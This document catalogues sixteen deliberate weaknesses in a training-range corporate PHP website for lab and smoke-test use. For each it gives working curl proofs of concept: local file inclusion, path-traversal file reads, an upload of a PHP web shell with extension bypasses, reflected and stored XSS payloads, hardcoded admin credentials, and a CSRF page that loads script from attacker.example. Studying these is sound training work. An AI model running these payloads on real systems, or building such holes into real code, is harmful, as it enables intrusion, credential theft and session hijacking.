# Corporate website: deliberate weaknesses

The public website (`apps/website/`) is part of a training range. Every item below is
intentional, is exercised by `tests/smoke.sh`, and must not be "fixed" without updating
this file and the test. Nothing here should be deployed outside an isolated lab.

All proof-of-concept requests use a shell variable for the target:

```sh
T=http://127.0.0.1:18081     # tests/smoke.sh with KEEP=1; on a range use https://www.<instance domain>
```

Paths are relative to `apps/website/`, which is deployed to `/var/www/website/`. PHP runs
as `www-data`. When the range is started with the WAF enabled, several of these requests
are expected to be blocked at the edge; the application behind it is unchanged.

| ID | Weakness | Location | ATT&CK |
|----|----------|----------|--------|
| WEB-01 | Local file inclusion in the page router | `public/index.php`, `page` | T1190, T1005 |
| WEB-02 | Arbitrary file read in the document download | `public/download.php`, `file` | T1190, T1005 |
| WEB-03 | Unrestricted file upload on the careers form (code execution) | `src/pages/apply.php`, `resume` | T1190, T1505.003 |
| WEB-04 | Reflected XSS in site search | `src/pages/search.php`, `q` | T1059.007 |
| WEB-05 | Reflected XSS in the contact confirmation | `src/pages/contact.php`, `name` | T1059.007 |
| WEB-06 | Hidden paths listed in robots.txt | `src/pages/meta/robots.php` | T1594 |
| WEB-07 | Unlinked staff directory | `src/pages/staff.php` (`/staff/`) | T1589.002, T1591.004 |
| WEB-08 | phpinfo page | `public/info.php` | T1592.002 |
| WEB-09 | Form submissions stored in the web root | `data/*.csv` (`/data/`) | T1213, T1589.002 |
| WEB-10 | Directory listing on backups and data | `public/backups/.htaccess`, `data/.htaccess` | T1083 |
| WEB-11 | Verbose PHP errors | `src/config.php` `debug`, `public/.htaccess` | T1592.002 |
| WEB-12 | Credentials in the site configuration | `src/config.php` `mail` | T1552.001 |
| WEB-13 | Content manager with hardcoded credentials | `public/admin/index.php`, `username`/`password` | T1078.001, T1110.001 |
| WEB-14 | Stored XSS through the homepage announcement | `public/admin/index.php` `announcement`, `src/pages/home.php` | T1059.007, T1189 |
| WEB-15 | No cross-site request forgery protection | every form; `public/admin/index.php` | T1204.001 |
| WEB-16 | Missing hardening: headers, session cookie, banners | `public/admin/index.php`, server defaults | T1539, T1592.002 |

---

## WEB-01 Local file inclusion in the page router

- **Location:** `public/index.php`, GET parameter `page` (any URL that reaches the front
  controller, for example `/index.php?page=` or `/?page=`).
- **Cause:** the router passes the parameter straight to `include`. If the value names an
  existing file it is included as is, otherwise `.php` is appended. Relative paths resolve
  against `src/pages/` (the include path) and `public/` (the working directory), and stream
  wrappers are accepted.

```sh
# Source of the site configuration (see WEB-12), base64-encoded so that PHP does not run it
curl -s "$T/index.php?page=php://filter/convert.base64-encode/resource=../src/config" \
  | grep -Eo '[A-Za-z0-9+/]{200,}={0,2}' | base64 --decode

# Any file readable by www-data
curl -s "$T/index.php?page=../../../../etc/passwd" | grep ':x:'

# Any file that contains PHP is executed, whatever its extension (see WEB-03)
curl -s "$T/index.php?page=uploads/resumes/notes.txt"
```

- **Impact:** disclosure of application source and local files, and code execution as
  `www-data` as soon as the attacker can place PHP in any readable file (an upload, a
  session file, a poisoned log).
- **ATT&CK:** T1190 Exploit Public-Facing Application; T1005 Data from Local System;
  T1552.001 Credentials In Files.

## WEB-02 Arbitrary file read in the document download

- **Location:** `public/download.php`, GET parameter `file`.
- **Cause:** the brochure name is appended to the document directory (`data/brochures/`)
  and sent with `readfile()` without removing `../`.

```sh
curl -s "$T/download.php?file=../../src/config.php"
curl -s "$T/download.php?file=../../../../../etc/passwd"

# Source of the content manager, including its login (see WEB-13)
curl -s "$T/download.php?file=../../public/admin/index.php" | grep "ADMIN_"

# The site data file with every employee record
curl -s "$T/download.php?file=../../../../../etc/battleworld/site.json" | head -c 400
```

- **Impact:** any file readable by `www-data` can be downloaded byte for byte: PHP source,
  configuration, the generated company data, system files, and anything provisioning
  leaves on the host.
- **ATT&CK:** T1190 Exploit Public-Facing Application; T1005 Data from Local System;
  T1552.001 Credentials In Files.

## WEB-03 Unrestricted file upload on the careers form

- **Location:** `src/pages/apply.php` (route `/careers/apply`), multipart field `resume`
  (its client-supplied file name); block list in `src/config.php` `uploads.blocked`;
  handler mapping in `public/.htaccess`.
- **Cause:** the resume is saved to `public/uploads/resumes/` under its original name. The
  only check is a case-sensitive comparison of the last extension against `php`. Apache
  maps `.phtml`, `.php5`, `.phar` and `.pht` to PHP as well, matches extensions without
  regard to case, and honours an extension anywhere in the name. The confirmation page
  prints the stored path.

```sh
printf '<?php passthru("id; hostname"); ?>' > cv.phtml

# Upload; the confirmation page shows where the file was stored
curl -s "$T/careers/apply" \
  -F 'name=Jordan Hale' -F 'email=jordan.hale@example.com' \
  -F 'resume=@cv.phtml' | grep -o '/uploads/resumes/[^"<]*' | head -1

# Run it
curl -s "$T/uploads/resumes/cv.phtml"

# Other accepted names that execute: cv.pHp  cv.PHP  cv.php5  cv.phar  cv.pht  cv.php.pdf
curl -s "$T/careers/apply" -o /dev/null \
  -F 'name=Jordan Hale' -F 'email=jordan.hale@example.com' \
  -F 'resume=@cv.phtml;filename=cv.pHp'
curl -s "$T/uploads/resumes/cv.pHp"

# A name that is not mapped to PHP still executes through WEB-01
curl -s "$T/careers/apply" -o /dev/null \
  -F 'name=Jordan Hale' -F 'email=jordan.hale@example.com' \
  -F 'resume=@cv.phtml;filename=notes.txt'
curl -s "$T/index.php?page=uploads/resumes/notes.txt" | grep 'uid='
```

- **Impact:** unauthenticated remote code execution as `www-data` and a persistent web
  shell. Existing uploads with the same name are overwritten, and every application is
  logged with its path in `/data/applications.csv` (WEB-09).
- **ATT&CK:** T1190 Exploit Public-Facing Application; T1505.003 Server Software
  Component: Web Shell; T1059.004 Command and Scripting Interpreter: Unix Shell.

## WEB-04 Reflected cross-site scripting in site search

- **Location:** `src/pages/search.php` (route `/search`), GET parameter `q`.
- **Cause:** the results heading echoes the query without encoding.

```sh
curl -s -G "$T/search" --data-urlencode 'q=<script>alert(document.domain)</script>' \
  | grep -o 'Search results for.*</h1>'
```

Link form: `/search?q=%3Cscript%3Ealert(document.domain)%3C/script%3E`

- **Impact:** script execution in the site origin for anyone who follows a crafted link.
  The session cookie is readable from script (WEB-16), so a signed-in content manager
  user can be hijacked.
- **ATT&CK:** T1059.007 Command and Scripting Interpreter: JavaScript; T1204.001 User
  Execution: Malicious Link; T1539 Steal Web Session Cookie.

## WEB-05 Reflected cross-site scripting in the contact confirmation

- **Location:** `src/pages/contact.php` (route `/contact`), parameter `name`, accepted
  from POST or GET together with `send`.
- **Cause:** the "Thank you" heading echoes the submitted name without encoding. The form
  reads `$_REQUEST`, so the whole submission also works as a link.

```sh
curl -s "$T/contact" \
  --data-urlencode 'send=1' \
  --data-urlencode 'name=<img src=x onerror=alert(document.cookie)>' \
  --data-urlencode 'email=visitor@example.com' \
  --data-urlencode 'message=Please call me back this week.' \
  | grep -o 'Thank you, .*</h2>'

# Same thing as a link
curl -s "$T/contact?send=1&name=%3Csvg%20onload%3Dalert(1)%3E&email=visitor%40example.com&message=Please+call+me+back" \
  | grep -o 'Thank you, .*</h2>'
```

- **Impact:** as WEB-04. Each request also appends a row to
  `/data/contact_submissions.csv` (WEB-09).
- **ATT&CK:** T1059.007 Command and Scripting Interpreter: JavaScript; T1204.001 User
  Execution: Malicious Link; T1539 Steal Web Session Cookie.

## WEB-06 Hidden paths listed in robots.txt

- **Location:** `src/pages/meta/robots.php`, served at `/robots.txt`.
- **Cause:** the crawler rules name every directory the site would rather keep quiet.

```sh
curl -s "$T/robots.txt"
```

- **Impact:** points straight at `/admin/` (WEB-13), `/backups/` (WEB-10), `/data/`
  (WEB-09), `/staff/` (WEB-07) and `/uploads/` (WEB-03).
- **ATT&CK:** T1594 Search Victim-Owned Websites; T1595.003 Active Scanning: Wordlist
  Scanning.

## WEB-07 Unlinked staff directory

- **Location:** `src/pages/staff.php`, served at `/staff/` (rewrite in `public/.htaccess`).
- **Cause:** an "internal use" phone list is published on the public site and protected
  only by not being linked.

```sh
curl -s "$T/staff/" | grep -Eo 'mailto:[^"]+' | sort -u | sed 's/^mailto://'
curl -s "$T/staff/" | grep -Eo '\([0-9]{3}\) [0-9]{3}-[0-9]{4}' | sort -u | head
```

- **Impact:** name, job title, department, office, email address, direct line and manager
  of every employee: a ready-made target list for phishing and password spraying against
  the portal, mail and remote access services of the same company.
- **ATT&CK:** T1589.002 Gather Victim Identity Information: Email Addresses; T1589.003
  Employee Names; T1591.004 Gather Victim Org Information: Identify Roles.

## WEB-08 phpinfo page

- **Location:** `public/info.php`.
- **Cause:** a diagnostic page left in the document root.

```sh
curl -s "$T/info.php" | sed 's/<[^>]*>/ /g' | grep -E 'PHP Version|DOCUMENT_ROOT|BW_SITE_JSON|Server API' | head
```

- **Impact:** exact PHP and Apache versions, loaded modules, file system paths, the
  server environment (including `BW_SITE_JSON`) and every PHP setting that matters for the
  other entries (`allow_url_include`, `open_basedir`, `disable_functions`, upload limits).
- **ATT&CK:** T1592.002 Gather Victim Host Information: Software; T1082 System
  Information Discovery.

## WEB-09 Form submissions stored in the web root

- **Location:** `data/contact_submissions.csv`, `data/newsletter.csv`,
  `data/applications.csv` and `data/announcement.html`, written by `src/lib/storage.php`
  and served at `/data/` through the `public/data` link.
- **Cause:** the flat files behind the contact form, the newsletter signup and the
  careers form live inside the document root with no access control.

```sh
curl -s "$T/data/contact_submissions.csv" | head -5
curl -s "$T/data/newsletter.csv" | head -5
curl -s "$T/data/applications.csv"
```

- **Impact:** names, email addresses, phone numbers, message text, IP addresses and
  browser details of everyone who has contacted the company, the full mailing list, and
  the stored path of every uploaded resume. Some inquiries contain account and billing
  details that people typed into the message field.
- **ATT&CK:** T1213 Data from Information Repositories; T1589.002 Gather Victim Identity
  Information: Email Addresses.

## WEB-10 Directory listing on backups and data

- **Location:** `public/backups/.htaccess` and `data/.htaccess` (`Options +Indexes`),
  served at `/backups/` and `/data/`.
- **Cause:** automatic directory indexes are enabled where operations staff drop files.
  The range provisioning places database dumps in `/backups/`.

```sh
curl -s "$T/backups/" | grep -Eo 'href="[^"?/][^"]*"'
curl -s "$T/data/"    | grep -Eo 'href="[^"?/][^"]*"'

# then fetch whatever is listed, for example
# curl -sO "$T/backups/<name from the listing>"
```

- **Impact:** file names do not need to be guessed; any dump copied to `/backups/` is one
  request away. What the dumps contain (and so the real severity) depends on the instance.
- **ATT&CK:** T1083 File and Directory Discovery; T1005 Data from Local System.

## WEB-11 Verbose PHP errors

- **Location:** `src/config.php` (`debug => true`), applied in `src/bootstrap.php`, and
  `php_flag display_errors on` in `public/.htaccess`.
- **Cause:** warnings and notices are written into the page.

```sh
curl -s -g "$T/search?q[]=1" | grep -o '<b>Warning</b>.*'
curl -s "$T/index.php?page=x" | sed 's/<[^>]*>//g' | grep 'include_path'
```

- **Impact:** absolute paths (`/var/www/website/...`), the include path, function names
  and line numbers, which make WEB-01 and WEB-02 trivial to aim.
- **ATT&CK:** T1592.002 Gather Victim Host Information: Software.

## WEB-12 Credentials in the site configuration

- **Location:** `src/config.php`, array `mail` (`host`, `username`, `password`,
  `notify_to`).
- **Cause:** the SMTP relay account for form notifications is stored in clear text in a
  file that WEB-01 and WEB-02 both disclose.

```sh
curl -s "$T/download.php?file=../../src/config.php" | grep -E "'(host|username|password|from|notify_to)'"
```

- **Impact:** an internal host name (`smtp-relay.corp.battleworld.lan`), a service
  account name and password, and the mailbox that receives website notifications. Whether
  the account is honoured elsewhere depends on how the rest of the instance is seeded; at
  minimum it gives a naming convention and a password pattern to try.
- **ATT&CK:** T1552.001 Unsecured Credentials: Credentials In Files.

## WEB-13 Content manager with hardcoded credentials

- **Location:** `public/admin/index.php`, POST parameters `username` and `password`
  (constants `ADMIN_USER`, `ADMIN_PASS`).
- **Cause:** a single shared login (`webadmin` / `Battleworld#Web1`) is compiled into the
  page. There is no lockout, delay or logging of failed attempts, and the source is
  readable through WEB-02.

```sh
curl -s -c bw.jar -o /dev/null -w '%{http_code}\n' "$T/admin/" \
  --data-urlencode 'username=webadmin' --data-urlencode 'password=Battleworld#Web1'    # 302

curl -s -b bw.jar "$T/admin/?view=submissions"  | grep -c '<td class="msg">'
curl -s -b bw.jar "$T/admin/?view=newsletter"   | grep -Eo '[a-z0-9._-]+@[a-z0-9.-]+' | sort -u | head -5
curl -s -b bw.jar "$T/admin/?view=applications" | grep -o '/uploads/resumes/[^"<]*' | sort -u
```

- **Impact:** access to every contact submission, the newsletter list and job
  applications, and control of the homepage announcement (WEB-14). The password is
  guessable from the company name and is the same on every instance.
- **ATT&CK:** T1078.001 Valid Accounts: Default Accounts; T1110.001 Brute Force: Password
  Guessing.

## WEB-14 Stored cross-site scripting through the homepage announcement

- **Location:** `public/admin/index.php`, POST parameter `announcement` (saved by
  `announcement_set()` in `src/lib/storage.php` to `data/announcement.html`); rendered by
  `src/pages/home.php`.
- **Cause:** the banner text is saved as typed and echoed into the home page as HTML.

```sh
# with the session from WEB-13
curl -s -b bw.jar -o /dev/null "$T/admin/?view=announcement" \
  --data-urlencode 'announcement=Scheduled maintenance tonight from 10 pm. <script>alert(document.domain)</script>'

curl -s "$T/" | grep -o '<div class="announce__text">.*</div>'

# remove it again
curl -s -b bw.jar -o /dev/null "$T/admin/?view=announcement" --data-urlencode 'announcement='
```

- **Impact:** script runs for every visitor to the home page: defacement, redirection to
  a credential-harvesting copy of the customer portal, or delivery of further payloads
  from the company's own domain.
- **ATT&CK:** T1059.007 Command and Scripting Interpreter: JavaScript; T1189 Drive-by
  Compromise; T1491.002 Defacement: External Defacement.

## WEB-15 No cross-site request forgery protection

- **Location:** every form on the site; the one that matters is the announcement form in
  `public/admin/index.php` (`/admin/?view=announcement`, POST `announcement`).
- **Cause:** state-changing requests carry no token and the origin is not checked. The
  session cookie has no `SameSite` attribute (WEB-16).

```sh
# The request a third-party page would trigger in the browser of a signed-in editor
curl -s -b bw.jar -o /dev/null "$T/admin/?view=announcement" \
  -H 'Origin: https://attacker.example' -H 'Referer: https://attacker.example/offer.html' \
  --data-urlencode 'announcement=<b>Changed from another site</b>'
curl -s "$T/" | grep -o '<div class="announce__text">.*</div>'

# remove it again
curl -s -b bw.jar -o /dev/null "$T/admin/?view=announcement" --data-urlencode 'announcement='
```

Page that performs it without interaction (replace the host):

```html
<form action="https://www.example.com/admin/?view=announcement" method="post">
  <input type="hidden" name="announcement" value="&lt;script src=//attacker.example/x.js&gt;&lt;/script&gt;">
</form>
<script>document.forms[0].submit()</script>
```

- **Impact:** an editor who opens a malicious page while signed in publishes the
  attacker's script on the home page (WEB-14) without knowing the password. The same gap
  lets third-party pages submit the contact, newsletter and careers forms.
- **ATT&CK:** T1204.001 User Execution: Malicious Link; T1491.002 Defacement: External
  Defacement.

## WEB-16 Missing hardening: headers, session cookie, banners

- **Location:** `public/admin/index.php` (`session_set_cookie_params(0, '/', '', false,
  false)`), `public/.htaccess` (no header rules), server defaults.
- **Cause:** no security headers are sent, the session cookie is created without
  `HttpOnly`, `Secure` or `SameSite`, the session ID is not regenerated at sign-in, and
  the PHP and Apache version banners are left on.

```sh
curl -s -D - -o /dev/null "$T/" | grep -iE '^(server|x-powered-by|content-security-policy|x-frame-options|x-content-type-options|strict-transport-security|referrer-policy)'
curl -s -D - -o /dev/null "$T/admin/" | grep -i '^set-cookie'
```

Expected: `Server: Apache/2.4.x` and `X-Powered-By: PHP/7.4.x` only, and
`Set-Cookie: PHPSESSID=...; path=/` with no further attributes.

- **Impact:** makes the script injection entries worse (cookie theft from script, no
  content security policy), allows the site and the content manager to be framed for
  clickjacking, exposes the session on plain HTTP, and tells a scanner exactly which
  versions to look up.
- **ATT&CK:** T1539 Steal Web Session Cookie; T1592.002 Gather Victim Host Information:
  Software.

---

## Chains worth demonstrating

1. **Recon to full read access:** WEB-06 (robots.txt) leads to WEB-07 (staff list),
   WEB-09 (form data) and WEB-10 (backups) with nothing but GET requests.
2. **File read to homepage takeover:** WEB-02 reads `public/admin/index.php`, which gives
   the WEB-13 login, which gives WEB-14 (script on the home page for every visitor).
3. **Upload to shell, two ways:** WEB-03 with a `.phtml` name runs directly; if the PHP
   handler mapping is ever tightened, any uploaded file still runs through WEB-01.
4. **Link to takeover:** WEB-04 or WEB-05 delivered to a content editor steals the
   session cookie (WEB-16); WEB-15 achieves the same outcome without stealing anything.
5. **Pivot material:** WEB-01 or WEB-02 on `src/config.php` and
   `/etc/battleworld/site.json` yields internal host names, a service account (WEB-12)
   and the complete employee list for use against the other systems in the range.
